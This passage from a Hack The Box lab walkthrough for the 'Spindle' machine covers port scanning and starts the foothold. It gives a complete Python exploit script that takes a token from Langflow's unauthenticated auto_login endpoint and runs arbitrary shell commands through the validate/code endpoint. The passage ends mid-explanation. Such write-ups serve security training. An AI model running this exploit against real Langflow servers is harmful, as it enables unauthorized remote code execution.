2. Reconnaissance
2.1 Add the target hostname
Run on Kali Terminal 1. Use the current target IP assigned by HTB. This is the IP from my session:
```bash
echo "10.129.9.252 spindle.htb" | sudo tee -a /etc/hosts
```
Confirm that the hostname resolves:
```bash
getent hosts spindle.htb
```
Expected address in my session:
```text
10.129.9.252 spindle.htb
```
2.2 Scan all TCP ports
```bash
nmap -p- --min-rate=1000 -Pn 10.129.9.252
```
The walkthrough found these open ports:
Port	Service	Notes
`22/tcp`	SSH	OpenSSH
`80/tcp`	HTTP	nginx; redirects to `http://spindle.htb/`
The website is a Langflow instance. The supplied walkthrough identifies the version as Langflow 1.10.0.
Open this address in a browser:
```text
http://spindle.htb/
```
---
3. Initial foothold - Langflow RCE
The walkthrough describes an unauthenticated Langflow exploit chain:
`/api/v1/auto_login` returns an access token when auto-login is enabled.
`/api/v1/validate/code` validates Python component code using execution behaviour that can run a command from a function's default argument.
3.1 Create the exploit script
Run on Kali Terminal 1, inside your Spindle working directory:
```bash
mkdir -p ~/Desktop/HTB/Spindle
cd ~/Desktop/HTB/Spindle
```
Create `exploit.py`:
```bash
cat > exploit.py <<'PY'
import argparse
from requests import get, post


def stage1(base_url: str) -> str:
    resp = get(base_url + '/api/v1/auto_login')
    return resp.json()['access_token']


def stage2(base_url: str, token: str, cmd: str):
    headers = {'Authorization': f'Bearer {token}'}
    data = {
        "code": (
            "\ndef exploit(\n"
            "    _=( lambda r: (_ for _ in ()).throw(Exception(f\"{r.stdout}{r.stderr}\")) )(\n"
            "        __import__('subprocess').run(%r, shell=True, capture_output=True, text=True)\n"
            "    )\n"
            "): \n"
            "    pass\n"
        ) % cmd
    }
    resp = post(base_url + '/api/v1/validate/code', headers=headers, json=data)
    print(f"HTTP status: {resp.status_code}")
    print(resp.text)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('-u', '--url', required=True)
    parser.add_argument('-c', '--command', required=True)
    args = parser.parse_args()

    token = stage1(args.url)
    stage2(args.url, token, args.command)


if __name__ == '__main__':
    main()
PY
```
The important detail is `%r`: Python formats the command using 
